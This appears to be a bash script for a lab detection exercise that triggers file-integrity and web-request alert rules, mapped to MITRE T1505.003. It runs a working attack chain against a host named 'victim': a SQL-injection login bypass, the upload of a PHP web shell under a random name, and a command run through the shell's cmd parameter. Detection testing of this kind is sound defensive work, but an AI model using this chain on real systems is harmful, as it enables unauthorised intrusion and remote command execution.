#!/usr/bin/env bash
# Scenario 4: upload a PHP web shell and use it (lab network only).
# login -> upload a uniquely-named copy of shell.php -> request it with ?cmd=id.
# Unique name => FIM always reports a NEW file (rule 554 -> 100140), not a change.
# Expected: 100140 (executable added), 100141 (cmd= request), 100142 (both).
# MITRE T1505.003 (web shell), T1059.004 (command execution).
set -uo pipefail
name="shell-$$-$RANDOM.php"
j=/tmp/wc.jar; rm -f "$j"
curl -s -c "$j" -o /dev/null --get \
  --data-urlencode "username=admin' --" --data-urlencode "password=x" \
  "http://victim/login"
curl -s -b "$j" -o /dev/null -F "file=@/attacks/payloads/shell.php;filename=${name}" "http://victim/upload"
sleep 10  # let realtime FIM report the new file (100140) before we invoke it (100141), so 100142 correlates in order
curl -s "http://victim/uploads/${name}?cmd=id"
echo
